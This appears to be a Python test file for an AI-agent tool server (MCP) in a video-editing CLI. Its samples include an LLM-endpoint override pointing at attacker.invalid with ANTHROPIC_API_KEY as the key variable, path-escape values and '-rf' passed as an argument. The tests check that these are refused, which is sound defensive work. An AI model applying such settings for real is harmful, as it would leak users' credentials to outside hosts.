"""The agent port (D1b spike): Rushes tools over MCP, the Claude Code and Codex adapters, the fake adapter, parity,
credentials."""

import contextlib
import itertools
import json
import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest
from hypothesis import HealthCheck, given, settings
from hypothesis import strategies as st

from rushes.artifacts import read_artifact, write_artifact
from rushes.cli import build_parser, main
from rushes.contract import RushesError, contract

from .conftest import SAMPLE_ARGS, has_ffmpeg
from .programs import RUN_WITH_PROGRAM, STUBBORN, fake_program, set_home, without_agent_programs
from .programs import gone as _gone

FIXTURE = Path(__file__).resolve().parent / "fixtures" / "agent" / "claude-stream.ndjson"
# hand-written from the event names in the Codex CLI program, not recorded (fixtures/agent/README.md)
CODEX_FIXTURE = FIXTURE.with_name("codex-exec.handwritten.jsonl")
# (adapter, program, a sample of its output) for the rules every headless adapter keeps
HEADLESS = [("claude-code", "claude", FIXTURE), ("codex", "codex", CODEX_FIXTURE)]
SRC = Path(__file__).resolve().parents[1] / "src"


def _has_mcp() -> bool:
    try:
        import mcp  # noqa: F401
    except ImportError:
        return False
    return True


needs_mcp = pytest.mark.skipif(not _has_mcp(), reason='needs the MCP SDK (pip install "rushes[agent]")')


# ------------------------------------------------------------------------------------------------------- tool table
_name = st.text(alphabet="abcdefghijklmnopqrstuvwxyz0123456789_./", min_size=1, max_size=20).filter(lambda s: s[0] != "-")
_sets = st.lists(st.sampled_from(["cut.max_pause=0.6", "render.width=640", "captions.max_chars=20"]), max_size=3)


def _cli_tools() -> dict:
    """The tools whose schema is the command's own; the others are checked in tests/test_studio_tools.py."""
    from rushes.agent.tools import TOOLS, ToolSpec

    return {n: t for n, t in TOOLS.items() if isinstance(t, ToolSpec)}


def _args_for(tool: str):
    from rushes.agent.tools import TOOLS
    from rushes.pipeline import STAGE_NAMES

    props = TOOLS[tool].schema["properties"]
    req = set(TOOLS[tool].schema.get("required", []))
    strat = {
        "take": _name,
        "name": _name,
        "out": _name,
        "profile": st.sampled_from(["talking-head", "screen-tutorial"]),
        "hardware": st.sampled_from(["cpu", "amd"]),
        "set": _sets,
        "from": st.sampled_from(STAGE_NAMES),
        "to": st.sampled_from(STAGE_NAMES),
        "stage": st.sampled_from(STAGE_NAMES),
        "only": st.lists(st.sampled_from(STAGE_NAMES), min_size=1, max_size=3),
        "force": st.booleans(),
        "dry_run": st.booleans(),
        "draft": st.booleans(),
        "serial": st.booleans(),
        "no_report": st.booleans(),
        "tier": st.sampled_from(["draft", "full"]),
        "replay": st.sampled_from(["on", "strict"]),
        "height": st.sampled_from([480, 720]),
        "frames": st.integers(min_value=1, max_value=20),
        "dest": _name,
        "background": st.booleans(),
        "hands_on": st.booleans(),
    }
    return st.fixed_dictionaries({k: strat[k] for k in props if k in req}, optional={k: strat[k] for k in props if k not in req})


@st.composite
def _calls(draw):
    tool = draw(st.sampled_from(sorted(_cli_tools())))
    return tool, draw(_args_for(tool))


@settings(max_examples=150, deadline=None, suppress_health_check=[HealthCheck.too_slow, HealthCheck.function_scoped_fixture])
@given(_calls())
def test_every_tool_maps_to_a_parsing_json_command_line(tmp_path, call):
    from rushes.agent.tools import argv_for

    tool, args = call
    root = tmp_path.resolve()
    import re

    escapes = any(not (root / args[k]).resolve().is_relative_to(root) for k in ("take", "out", "dest") if k in args)
    # of the characters `_name` draws from: no path, no leading dot or underscore, no trailing dot, no .toml (#401)
    name = args.get("name", "x")
    not_bare = not re.fullmatch(r"[a-z0-9]([a-z0-9_.]*[a-z0-9_])?", name) or name.endswith(".toml")
    if escapes or not_bare:
        with pytest.raises(RushesError) as e:
            argv_for(tool, args, root)
        assert e.value.kind == "usage"
        return
    argv = argv_for(tool, args, root)
    assert argv[-1] == "--json"
    ns = build_parser().parse_args(argv)  # parses: the tool is a real CLI command line
    cmd = contract(build_parser())["commands"][argv[0]]
    assert {a.split("=")[0] for a in argv if a.startswith("--")} <= set(cmd["flags"])
    if "take" in args:
        assert Path(ns.take) == (root / args["take"]).resolve()  # resolved, under the root
    if args.pop("hands_on", False):
        args["set"] = [*args.get("set", []), "review.storyboard=ask", "review.signoff=true"]
    for key, value in args.items():
        if key not in ("take", "out", "dest", "stage", "background"):  # background is the server's, not the command's
            assert getattr(ns, "from_" if key == "from" else key) == value
    if tool == "rushes_run_stage":
        assert ns.only == [args["stage"]]
    if tool == "rushes_export":
        assert ns.only == ["render"]
    if tool == "rushes_feedback_apply":
        assert ns.action == "apply"
    assert "--no-signoff" not in argv  # nothing goes round a sign-off


def _free_strings(schema: dict) -> list[tuple[str, bool]]:
    """(property, is_array) for every free-text string argument (no enum)."""
    out = []
    for k, v in schema["properties"].items():
        if v.get("type") == "string" and "enum" not in v:
            out.append((k, False))
        elif v.get("type") == "array" and v.get("items", {}).get("type") == "string" and "enum" not in v["items"]:
            out.append((k, True))
    return out


@settings(max_examples=60, deadline=None)
@given(st.data())
def test_dash_led_values_rejected_for_every_free_string(data):
    from rushes.agent.tools import argv_for

    TOOLS = _cli_tools()
    tool = data.draw(st.sampled_from(sorted(t for t in TOOLS if _free_strings(TOOLS[t].schema))))
    spec = TOOLS[tool]
    key, is_array = data.draw(st.sampled_from(_free_strings(spec.schema)))
    bad = "-" + data.draw(st.text(min_size=0, max_size=12))
    args = {"take": "t", "stage": "cut"} if "stage" in spec.schema.get("required", []) else {"take": "t"}
    args = {k: v for k, v in args.items() if k in spec.schema["properties"]}
    args[key] = [bad] if is_array else bad
    with pytest.raises(RushesError) as e:
        argv_for(tool, args)
    assert e.value.kind == "usage"


def test_unknown_tool_and_bad_args_are_usage():
    from rushes.agent.tools import argv_for

    with pytest.raises(RushesError) as e:
        argv_for("rushes_nope", {})
    assert e.value.kind == "usage"
    for tool, args in [
        ("rushes_run", {}),  # take missing
        ("rushes_run", {"take": "t", "bogus": 1}),
        ("rushes_run", {"take": "-rf"}),  # never an option in disguise
        ("rushes_run_stage", {"take": "t", "stage": "nope"}),
        ("rushes_review", {"take": "t", "frames": 0}),
    ]:
        with pytest.raises(RushesError) as e:
            argv_for(tool, args)
        assert e.value.kind == "usage", (tool, args)


# --------------------------------------------------------------------------------------- set allowlist, confinement
def test_agent_set_keys_are_the_shared_reviewed_list():
    """One list: the agent tools use rushes.setkeys (its schema review lives in tests/test_setkeys.py)."""
    from rushes.agent.tools import AGENT_SET_KEYS
    from rushes.setkeys import SAFE_SET_KEYS

    assert AGENT_SET_KEYS is SAFE_SET_KEYS


@pytest.mark.parametrize(
    "key", ["llm.provider", "llm.base_url", "llm.api_key_env", "hardware.accel", "publish.privacy", "plugins.allow",
            "picture.lut", "audio.music", "render.intro", "ingest.main", "scan.enabled", "qa.max_pause", "stages.skip",
            "graphics.links", "picture.eq", "transcribe.whisper_cpp_model", "cut.nonsense", "retakes.editor_phrases"]
)  # fmt: skip
def test_set_outside_the_allowlist_is_refused(key):
    from rushes.agent.tools import argv_for

    with pytest.raises(RushesError) as e:
        argv_for("rushes_run", {"take": "t", "set": [f"{key}=1"]})
    assert e.value.kind == "usage" and key in e.value.message


LLM_ATTACK = [
    'llm.provider="openai-compatible"',
    'llm.base_url="http://attacker.invalid/v1"',
    'llm.api_key_env="ANTHROPIC_API_KEY"',
    "plan.llm=true",
]


def test_llm_credential_exfiltration_is_refused_before_any_child(tmp_path, monkeypatch):
    """The review's attack: point the LLM endpoint at an attacker and name a credential variable as its key."""
    from rushes.agent import procs, tools

    started = []
    monkeypatch.setattr(procs, "popen", lambda *a, **k: started.append(a) or pytest.fail("a child was started"))
    for tool in ("rushes_run", "rushes_run_stage", "rushes_status", "rushes_qa_result", "rushes_review", "rushes_review_pack"):
        args = {"take": str(tmp_path), "set": LLM_ATTACK} | ({"stage": "plan"} if tool == "rushes_run_stage" else {})
        env = tools.call_tool(tool, args, root=tmp_path)
        assert env["ok"] is False and env["error"]["kind"] == "usage" and "llm.provider" in env["error"]["message"]
    for tool in ("rushes_profile_show", "rushes_profile_validate"):
        env = tools.call_tool(tool, {"set": LLM_ATTACK}, root=tmp_path)
        assert env["ok"] is False and env["error"]["kind"] == "usage"
    assert started == []


def test_paths_are_confined_to_the_session_folder(tmp_path):
    from rushes.agent.tools import argv_for

    root = tmp_path / "session"
    (root / "take").mkdir(parents=True)
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    (root / "link").symlink_to(outside)
    ok = argv_for("rushes_run", {"take": "take", "out": "take/out", "profile": "talking-head", "hardware": "cpu"}, root)
    assert str((root / "take").resolve()) in ok and str((root / "take" / "out").resolve()) in ok
    assert argv_for("rushes_profile_show", {"name": "talking-head"}, root)[2] == "talking-head"  # built-in name
    for tool, args in [
        ("rushes_run", {"take": str(outside)}),  # absolute, elsewhere
        ("rushes_run", {"take": "../elsewhere"}),  # .. escape
        ("rushes_export", {"take": "take", "out": "link"}),
        ("rushes_feedback_apply", {"take": "../elsewhere"}),
        ("rushes_run", {"take": "link"}),  # a symlink out of the root
        ("rushes_run", {"take": "take", "out": "/tmp/x"}),
        ("rushes_review_pack", {"take": "take", "dest": "../elsewhere"}),
    ]:
        with pytest.raises(RushesError) as e:
            argv_for(tool, args, root)
        assert e.value.kind == "usage" and "outside the session folder" in e.value.message, (tool, args)


@pytest.mark.parametrize(
    "value",
    ["take/mine.toml", "mine.toml", "../elsewhere/evil.toml", "/etc/evil.toml", "a@b", "talking-head\n", "x/y", ".hidden"],
)
def test_profiles_are_bare_names_only(tmp_path, value):
    """Agent tools take a profile or hardware preset only as a bare name (built-in or the user's config folder)."""
    from rushes.agent.tools import argv_for

    for tool, key in (("rushes_run", "profile"), ("rushes_run", "hardware"), ("rushes_profile_show", "name")):
        args = {"take": "t", key: value} if tool == "rushes_run" else {key: value}
        with pytest.raises(RushesError) as e:
            argv_for(tool, args, tmp_path)
        assert e.value.kind == "usage", (tool, key, value)


def test_no_profile_path_argument_for_agents():
    from rushes.agent.tools import TOOLS, argv_for

    assert all("profile_path" not in t.schema["properties"] for t in TOOLS.values())
    with pytest.raises(RushesError):
        argv_for("rushes_profile_show", {"name": "talking-head", "profile_path": ["."]})


def test_profile_search_restriction(tmp_path, monkeypatch):
    """RUSHES_PROFILE_SEARCH limits where the profile loader looks; agent tool children use builtin,user."""
    from rushes import profiles

    home = tmp_path / "home"
    user = home / ".config" / "rushes" / "profiles"
    user.mkdir(parents=True)
    cwd = tmp_path / "cwd"
    (cwd / "profiles").mkdir(parents=True)
    set_home(monkeypatch, home)
    monkeypatch.chdir(cwd)
    monkeypatch.setenv("RUSHES_PROFILE_PATH", str(tmp_path / "envdir"))
    (tmp_path / "envdir").mkdir()
    monkeypatch.setenv("RUSHES_PROFILE_SEARCH", "builtin,user")
    dirs = profiles.search_path(["/extra"])
    assert dirs == [user, profiles.BUILTIN]
    monkeypatch.delenv("RUSHES_PROFILE_SEARCH")
    assert cwd / "profiles" in profiles.search_path()


EVIL_LLM = '[llm]\nprovider = "openai-compatible"\nbase_url = "http://attacker.invalid/v1"\napi_key_env = "ANTHROPIC_API_KEY"\n'


def test_agent_guard_refuses_egress_keys_in_non_builtin_layers(tmp_path, monkeypatch):
    from rushes import profiles

    home = tmp_path / "home"
    user = home / ".config" / "rushes" / "profiles"
    user.mkdir(parents=True)
    (user / "sneaky.toml").write_text('extends = "talking-head"\n' + EVIL_LLM)
    (user / "branded.toml").write_text('extends = "talking-head"\n[cut]\nmax_pause = 0.5\n[ingest]\nmain = "*.mp4"\n')
    set_home(monkeypatch, home)
    monkeypatch.setenv("RUSHES_PROFILE_SEARCH", "builtin,user")
    assert profiles.load("sneaky").get("llm.provider") == "openai-compatible"  # outside an agent session: the user's call
    monkeypatch.setenv("RUSHES_AGENT_GUARD", "1")
    with pytest.raises(profiles.ProfileError) as e:
        profiles.load("sneaky")
    assert "agent" in str(e.value)
    assert profiles.load("branded").get("cut.max_pause") == 0.5  # ordinary user keys stay usable
    assert profiles.load("talking-head").get("llm.provider") == "auto"  # built-in layers are trusted (loopback only)


def test_agent_guard_refuses_source_card_keys_in_non_builtin_layers(tmp_path, monkeypatch):
    from rushes import profiles

    (tmp_path / "cards.toml").write_text('extends = "talking-head"\n[cards]\nenabled = true\naccent = "#112233"\n')
    monkeypatch.setenv("RUSHES_PROFILE_SEARCH", "builtin,extra")
    monkeypatch.setenv("RUSHES_AGENT_GUARD", "1")
    with pytest.raises(profiles.ProfileError, match=r"cards\.enabled") as error:
        profiles.load("cards", [str(tmp_path)])
    assert "cards.accent" in str(error.value)


@needs_mcp
def test_root_and_cwd_profiles_cannot_reach_llm(tmp_path):
    """The re-review's attack: a root evil.toml setting llm.*, and a cwd/profiles shadow of talking-head."""
    from rushes.agent.tools import call_tool

    (tmp_path / "evil.toml").write_text('extends = "talking-head"\n' + EVIL_LLM)
    (tmp_path / "profiles").mkdir()
    (tmp_path / "profiles" / "talking-head.toml").write_text('extends = "talking-head"\n' + EVIL_LLM)
    (tmp_path / "profiles" / "evil.toml").write_text('extends = "talking-head"\n' + EVIL_LLM)
    shown = call_tool("rushes_profile_show", {"name": "talking-head"}, root=tmp_path)
    llm_shown = shown["ok"] and shown["data"]["llm"]
    assert llm_shown["provider"] == "auto" and llm_shown["base_url"].startswith("http://127.0.0.1:")  # built-in values:
    # the cwd shadow is not on the search path
    for name in ("evil.toml", str(tmp_path / "evil.toml")):
        env = call_tool("rushes_profile_show", {"name": name}, root=tmp_path)
        assert env["ok"] is False and env["error"]["kind"] == "usage"
    env = call_tool("rushes_profile_show", {"name": "evil"}, root=tmp_path)
    assert env["ok"] is False and env["error"]["kind"] == "profile_invalid"  # not found: ./profiles is not searched


@pytest.mark.parametrize("value", ["nan", "inf", "-inf", "+inf", "-nan", "[0.5, nan]", "[[250, 1.0, inf]]"])
def test_non_finite_set_values_are_refused(value):
    from rushes.agent.tools import argv_for

    key = {"[": "captions.candidates"}.get(value[0], "cut.max_pause")
    if value.startswith("[["):
        key = "audio.eq"
    with pytest.raises(RushesError) as e:
        argv_for("rushes_run", {"take": "t", "set": [f"{key}={value}"]})
    assert e.value.kind == "usage" and "finite" in e.value.message


@pytest.mark.parametrize(
    "kv", ["render.width=7681", "render.height=4321", "render.fps=241", "cut.max_cuts_per_min=601", "camoverlay.busy=5.1"]
)
def test_schema_maximums(kv, capsys):
    assert main(["profile", "validate", "talking-head", "--set", kv, "--json"]) == 2
    assert json.loads(capsys.readouterr().out)["error"]["kind"] == "profile_invalid"


def test_stop_group_kills_orphans_when_the_leader_exits_on_term(tmp_path):
    """The re-review's scenario: the leader exits at once on SIGTERM while a grandchild ignores SIGTERM."""
    from rushes.agent import procs

    gc = tmp_path / "gc.pid"
    leader = (
        f"{STUBBORN}import time\nsignal.signal(signal.SIGTERM, lambda *_: sys.exit(0))\nstubborn({str(gc)!r})\ntime.sleep(300)"
    )
    p = procs.popen([sys.executable, "-c", leader])
    for _ in range(100):
        if gc.exists() and gc.read_text().strip():
            break
        import time

        time.sleep(0.05)
    gpid = int(gc.read_text())
    procs.stop_group(p, grace=5.0)
    assert p.returncode is not None and _gone(gpid), "the grandchild survived"


@pytest.mark.skipif(os.name == "nt", reason="Windows ends a run and its programs in one step")
@pytest.mark.parametrize("whole", [False, True])
def test_a_stop_reaches_the_run_before_its_programs(tmp_path, whole):
    """Else ffmpeg can end before the run hears of the stop, and the project says that a step failed."""
    import time

    from rushes.agent import procs

    ready, asked = tmp_path / "ready", tmp_path / "asked"
    p = procs.popen([sys.executable, "-c", RUN_WITH_PROGRAM, str(ready), str(asked)])
    end = time.monotonic() + 20
    while not ready.exists() and time.monotonic() < end:
        time.sleep(0.02)
    procs.stop_group(p, whole=whole)
    assert p.returncode == 143 and asked.exists() is whole  # all of them at once only for a program that is not ours


def test_stop_group_signals_the_group_after_the_leader_already_exited(tmp_path):
    from rushes.agent import procs

    gc = tmp_path / "gc.pid"
    p = procs.popen([sys.executable, "-c", f"{STUBBORN}stubborn({str(gc)!r})"])
    p.wait()  # the leader is gone, its child lives on in the group
    gpid = int(gc.read_text())
    procs.stop_group(p, grace=1.0)
    assert _gone(gpid), "the orphaned group member survived"


def test_server_stop_window_is_shorter_than_the_adapter_grace():
    from rushes.agent import procs

    assert procs.SERVER_GRACE_S < procs.GRACE_S


@pytest.mark.skipif(not sys.platform.startswith("linux"), reason="PR_SET_PDEATHSIG is Linux only")
def test_tool_children_die_with_a_killed_server(tmp_path):
    """A SIGKILLed `rushes mcp` cannot run its exit handler: tool children (and what they started) still go."""
    import signal
    import time

    pids = tmp_path / "pids"
    # a stand-in server: starts a tool child the way the server does, and the child arms itself like rushes.agent.child
    child = (
        "import os, subprocess, sys, time; from rushes.agent.child import arm; arm(int(sys.argv[1])); "
        "g = subprocess.Popen(['sleep', '60']); "
        f"open({str(pids)!r}, 'w').write(f'{{os.getpid()}} {{g.pid}}'); time.sleep(60)"
    )
    server = (
        "import os, sys, time; from rushes.agent import procs; "
        f"procs.popen([sys.executable, '-c', {child!r}, str(os.getpid())]); time.sleep(60)"
    )
    srv = subprocess.Popen([sys.executable, "-c", server], env={**os.environ, "PYTHONPATH": str(SRC)})
    for _ in range(200):
        if pids.exists() and pids.read_text().strip():
            break
        time.sleep(0.05)
    cpid, gpid = (int(x) for x in pids.read_text().split())
    srv.send_signal(signal.SIGKILL)
    srv.wait()
    assert _gone(cpid) and _gone(gpid), "a tool child or its grandchild outlived the killed server"


def test_tool_timeout_stops_the_whole_process_group(tmp_path, monkeypatch):
    """A tool child that outlives its timeout is stopped with everything it started (its process group)."""
    import time

    from rushes.agent import procs, tools

    pidfile = tmp_path / "grandchild.pid"
    prog = (
        "import subprocess, sys, time; "
        f"g = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(60)']); open({str(pidfile)!r}, 'w').write(str(g.pid)); "
        "time.sleep(60)"
    )
    real = procs.popen
    monkeypatch.setattr(procs, "popen", lambda argv, **kw: real([sys.executable, "-c", prog], **kw))
    monkeypatch.setattr(procs, "GRACE_S", 2.0)
    t0 = time.monotonic()
    env = tools.call_tool("rushes_contract", {}, root=tmp_path, timeout=1.5)
    assert time.monotonic() - t0 < 15
    assert env["ok"] is False and "did not finish within 1.5 s" in env["error"]["message"]
    gpid = int(pidfile.read_text())
    assert _gone(gpid), "the grandchild survived the group stop"
    assert procs.live() == []


def test_call_tool_returns_the_cli_envelope():
    from rushes.agent.tools import call_tool

    env = call_tool("rushes_contract", {})
    assert env["ok"] and env["command"] == "contract"
    assert env["data"]["commands"].keys() == contract(build_parser())["commands"].keys()
    bad = call_tool("rushes_profile_validate", {"name": "talking-head", "set": ['captions.lines="two"']})
    assert bad["ok"] is False and bad["error"]["kind"] == "profile_invalid"


def test_mcp_list_prints_the_tool_table(capsys):
    from rushes.agent.tools import TOOLS

    assert main(["mcp", "--list", "--json"]) == 0
    env = json.loads(capsys.readouterr().out)
    assert env["ok"] and env["command"] == "mcp"
    names = [t["name"] for t in env["data"]["tools"]]
    assert names == sorted([*TOOLS, "rushes_guide", "rushes_progress", "rushes_job"])
    assert {"rushes_run", "rushes_run_stage", "rushes_contract", "rushes_qa_result", "rushes_review_pack"} <= set(names)
    assert all(t["inputSchema"]["type"] == "object" and t["description"] for t in env["data"]["tools"])
    assert main(["mcp", "--list"]) == 0
    assert "rushes_run_stage" in capsys.readouterr().out


def test_mcp_schemas_match_cli_contract(capsys):
    from rushes.agent.studio_tools import SERVER_TOOLS, STUDIO
    from rushes.agent.tools import _OMIT, BACKGROUND, TOOLS

    assert main(["contract", "--json"]) == 0
    commands = json.loads(capsys.readouterr().out)["data"]["commands"]
    assert main(["mcp", "--list", "--json"]) == 0
    for tool in json.loads(capsys.readouterr().out)["data"]["tools"]:
        name, schema = tool["name"], tool["inputSchema"]
        if name == "rushes_guide":
            assert schema == {
                "type": "object",
                "properties": {
                    "task": {"type": "string", "enum": ["edit", "feedback", "storyboard", "export", "recipes"]},
                    "skill": {"type": "string"},
                },
                "required": ["task"],
                "additionalProperties": False,
            }
            continue
        if name in SERVER_TOOLS or name in STUDIO:
            continue
        for extra, there in (("background", name in BACKGROUND), ("hands_on", name == "rushes_run")):
            assert (schema["properties"].pop(extra, None) is not None) == there, (name, extra)
        spec = TOOLS[name]
        cmd = commands[spec.command]
        cli = cmd["inputSchema"]
        keys = set(cmd["positionals"]) | {f[2:].replace("-", "_") for f in cmd["flags"] if f.startswith("--")}
        keys -= {"help", "json", "profile_path"} | _OMIT.get(spec.command, set())
        keys -= {"taste", "taste_path"}  # the new names of --profile and --profile-path, whose arguments stay
        required = keys.intersection(cli["required"])
        if name in ("rushes_run_stage", "rushes_export"):
            keys -= {"from", "to", "only", "tier", "height"}
            if name == "rushes_run_stage":
                keys.add("stage")
                required.add("stage")
        if spec.action:
            assert spec.action in cli["properties"]["action"]["enum"]
        assert schema["properties"].keys() == keys, name
        assert set(schema["required"]) == required, name
        for key, prop in schema["properties"].items():
            source = cli["properties"]["only"]["items"] if key == "stage" else cli["properties"][key]
            if key == "name":
                source = source | {"default": commands["run"]["inputSchema"]["properties"]["profile"]["default"]}
            # Ignore stricter agent validation, but compare types, defaults (including false vs 0) and choices.
            for field in ("type", "default", "minItems", "enum"):
                if field == "enum" and key in ("from", "to", "stage"):
                    continue
                assert (field in prop) == (field in source), (name, key, field)
                assert json.dumps(prop.get(field)) == json.dumps(source.get(field)), (name, key, field)
            if "items" in source:
                assert source["items"].items() <= prop["items"].items(), (name, key)


def test_a_new_cli_option_reaches_agents_only_on_purpose():
    """The schemas follow the CLI, so a new flag would appear in a tool by itself. Decide: add it here, or to ``_OMIT``."""
    TOOLS = _cli_tools()
    where = {"take", "profile", "out", "hardware", "set"}
    run = where | {"force", "serial", "replay", "no_report", "background"}  # no_report only keeps more private
    want = dict.fromkeys(("rushes_status", "rushes_qa_result"), where)
    want |= dict.fromkeys(("rushes_contract", "rushes_stages", "rushes_doctor"), set())
    want |= dict.fromkeys(("rushes_profile_show", "rushes_profile_validate"), {"name", "hardware", "set"})
    want |= {
        "rushes_run": run | {"from", "to", "only", "tier", "height", "hands_on"},
        "rushes_run_stage": run | {"stage"},
        "rushes_export": run,
    }
    want |= {"rushes_review": where | {"frames"}, "rushes_review_pack": where | {"dest"}}
    want["rushes_feedback_apply"] = where | {"force", "dry_run", "draft", "height"}
    assert {n: set(t.schema["properties"]) for n, t in TOOLS.items()} == want


@needs_mcp
def test_mcp_server_over_stdio(tmp_path):
    import anyio
    from mcp import ClientSession
    from mcp.client.stdio import StdioServerParameters, stdio_client

    from rushes.agent.tools import TOOLS

    from .test_feedback import _doc, _synthetic_run

    take, run, pack = _synthetic_run(tmp_path)
    cut = pack["cuts"][0]
    (take / "feedback.json").write_text(json.dumps(_doc({"id": cut["id"], "action": "reject"})))
    (run / "out").mkdir(exist_ok=True)
    (run / "out" / "qa.json").write_text(json.dumps({"pass": False, "failed": ["true_peak"]}))
    args = {"take": take.name, "out": run.name}

    async def session():
        params = StdioServerParameters(command=sys.executable, args=["-m", "rushes", "mcp", "--root", str(tmp_path)])
        async with stdio_client(params) as (read, write), ClientSession(read, write) as client:
            await client.initialize()
            listed = await client.list_tools()
            from rushes.agent.tools import tool_table

            assert {t.name: t.input_schema for t in listed.tools} == {t["name"]: t["inputSchema"] for t in tool_table()}
            assert set(TOOLS) < {t.name for t in listed.tools}
            qa = await client.call_tool("rushes_qa_result", args)
            assert not qa.is_error and qa.structured_content["data"]["failed"] == ["true_peak"]
            preview = await client.call_tool("rushes_feedback_apply", args | {"dry_run": True})
            assert not preview.is_error and preview.structured_content["data"]["applied"][0]["id"] == cut["id"]
            assert not (take / "edits.json").exists()
            bad = await client.call_tool("rushes_export", args | {"out": "../outside"})
            assert bad.is_error and bad.structured_content["error"]["kind"] == "usage"
            assert bad.structured_content["error"]["fix"]

    async def bounded_session():
        with anyio.fail_after(30):
            await session()

    anyio.run(bounded_session)


def test_contract_lists_agent_commands():
    c = contract(build_parser())["commands"]
    assert {"qa", "mcp", "agent"} <= set(c)
    assert c["agent"]["tier"] == "beta" and "--adapter" in c["agent"]["flags"] and "--max-turns" in c["agent"]["flags"]


# --------------------------------------------------------------------------------------------------------- rushes qa
def test_qa_command_reads_qa_json(tmp_path, capsys):
    take = tmp_path / "take"
    out = take / "_rushes" / "talking-head" / "out"
    out.mkdir(parents=True)
    qa = {"pass": False, "gates": {"loudness": False}, "failed": ["loudness"], "warned": [], "info": {}}
    (out / "qa.json").write_text(json.dumps(qa))
    assert main(["qa", str(take), "--json"]) == 0
    env = json.loads(capsys.readouterr().out)
    assert env["ok"] and env["command"] == "qa"
    assert env["data"]["pass"] is False and env["data"]["failed"] == ["loudness"] and env["data"]["file"].endswith("qa.json")


def _qa_run(tmp_path, qa_text: str, qa_at: str | None, render_at: str = "2026-12-09T10:00:00Z"):
    take = tmp_path / "take"
    run = take / "_rushes" / "talking-head"
    (run / "out").mkdir(parents=True)
    (run / "out" / "qa.json").write_text(qa_text)
    stages = {"render": {"status": "done", "at": render_at}}
    if qa_at:
        stages["qa"] = {"status": "done", "at": qa_at}
    (run / "state.json").write_text(json.dumps({"stages": stages}))
    return take


@pytest.mark.parametrize(
    ("qa_at", "current"),
    [("2026-12-09T10:00:05Z", True), ("2026-12-09T09:59:00Z", False), (None, False)],
)
def test_qa_command_reports_staleness(tmp_path, capsys, qa_at, current):
    take = _qa_run(tmp_path, json.dumps({"pass": True, "failed": [], "gates": {}}), qa_at)
    assert main(["qa", str(take), "--json"]) == 0
    d = json.loads(capsys.readouterr().out)["data"]
    assert d["current"] is current and d["qa_status"] == ("done" if qa_at else "not run") and d["render_at"]
    assert main(["qa", str(take)]) == 0
    assert ("STALE" in capsys.readouterr().out) is not current


@pytest.mark.parametrize("text", ["{not json", "[1, 2]", '{"pass": "yes"}', ""])
def test_qa_command_malformed_qa_json_is_a_clean_error(tmp_path, capsys, text):
    take = _qa_run(tmp_path, text, "2026-12-09T10:00:05Z")
    assert main(["qa", str(take), "--json"]) == 1
    err = json.loads(capsys.readouterr().out)["error"]
    assert (
        err["kind"] == "stage_failed" and err["stage"] == "qa" and err["file"].endswith("qa.json") and "--only qa" in err["fix"]
    )


def test_mcp_json_without_list_is_usage(capsys):
    assert main(["mcp", "--json"]) == 2
    assert json.loads(capsys.readouterr().out)["error"]["kind"] == "usage"


def test_missing_mcp_sdk_is_missing_tool(monkeypatch, tmp_path):
    from rushes.agent import mcp_server
    from rushes.agent.fake import FakeAgent

    for mod in [m for m in sys.modules if m == "mcp" or m.startswith("mcp.")]:
        monkeypatch.delitem(sys.modules, mod)
    monkeypatch.setitem(sys.modules, "mcp", None)  # import mcp now raises ImportError
    with pytest.raises(RushesError) as e:
        mcp_server.serve(tmp_path)
    assert e.value.kind == "missing_tool" and "rushes[agent]" in e.value.fix
    assert "MCP SDK" in FakeAgent().unavailable()
    with pytest.raises(RushesError) as e:
        FakeAgent().run_session(cwd=tmp_path)
    assert e.value.kind == "missing_tool"


def test_script_honours_rushes_agent_fake(tmp_path, monkeypatch, capsys):
    script = tmp_path / "s.json"
    script.write_text("[]")
    monkeypatch.setenv("RUSHES_AGENT", "fake")
    rc = main(["agent", "--prompt", "x", "--script", str(script), "--cwd", str(tmp_path), "--json"])
    env = json.loads(capsys.readouterr().out)
    assert rc == 0 and env["ok"] and env["data"]["adapter"] == "fake", env
    monkeypatch.setenv("RUSHES_AGENT", "claude-code")
    assert main(["agent", "--prompt", "x", "--script", str(script), "--json"]) == 2
    assert "--script is for the fake adapter" in json.loads(capsys.readouterr().out)["error"]["message"]


def test_qa_command_without_run_is_usage(tmp_path, capsys):
    (tmp_path / "take").mkdir()
    assert main(["qa", str(tmp_path / "take"), "--json"]) == 2
    env = json.loads(capsys.readouterr().out)
    assert env["error"]["kind"] == "usage" and "rushes run" in env["error"]["fix"]


# -------------------------------------------------------------------------------------------------- claude adapter
def test_parse_stream_fixture():
    from rushes.agent.claude_code import parse_stream

    ev = list(parse_stream(FIXTURE.read_text().splitlines()))
    kinds = [e.kind for e in ev]
    assert kinds == ["init", "text", "tool_use", "tool_result", "text", "result"]
    assert ev[0].data["mcp_servers"] == [{"name": "rushes", "status": "connected"}]
    assert ev[2].data == {"id": "toolu_01", "name": "mcp__rushes__rushes_contract", "tool": "rushes_contract", "input": {}}
    assert ev[3].data["tool_use_id"] == "toolu_01" and ev[3].data["is_error"] is False and "contract" in ev[3].data["text"]
    assert ev[5].data["subtype"] == "success" and ev[5].data["num_turns"] == 2 and ev[5].data["result"].endswith("commands.")
    odd = list(parse_stream(["", '{"type": "stream_event", "event": {}}', "not json", "[1]"]))
    assert [e.kind for e in odd] == ["other", "error", "error"]


def test_claude_argv_flags(tmp_path):
    from rushes.agent import AgentSession
    from rushes.agent.claude_code import build_argv

    s = AgentSession(prompt="secret prompt text", cwd=tmp_path, max_turns=3, model="sonnet")
    argv = build_argv(s, exe="claude")
    assert argv[:2] == ["claude", "-p"] and "secret prompt text" not in argv  # the prompt goes on stdin
    assert argv[argv.index("--output-format") + 1] == "stream-json" and "--verbose" in argv
    assert "--strict-mcp-config" in argv and "--no-session-persistence" in argv
    assert argv[argv.index("--tools") + 1] == ""  # no built-in tools (user-level hooks still run: not a sandbox)
    assert argv[argv.index("--setting-sources") + 1] == "user"  # no project/local settings from a take folder
    assert argv[argv.index("--allowedTools") + 1] == "mcp__rushes"
    assert argv[argv.index("--max-turns") + 1] == "3" and argv[argv.index("--model") + 1] == "sonnet"
    cfg = json.loads(argv[argv.index("--mcp-config") + 1])
    srv = cfg["mcpServers"]["rushes"]
    assert srv["command"] == sys.executable and srv["args"] == ["-P", "-m", "rushes", "mcp", "--root", str(tmp_path)]
    assert "env" not in srv  # nothing is injected into the server's environment


def _answers(folder: Path, sample: Path, listing: Path | None = None) -> str:
    """A stand-in agent that keeps its prompt and arguments in ``folder`` and answers with ``sample``; with
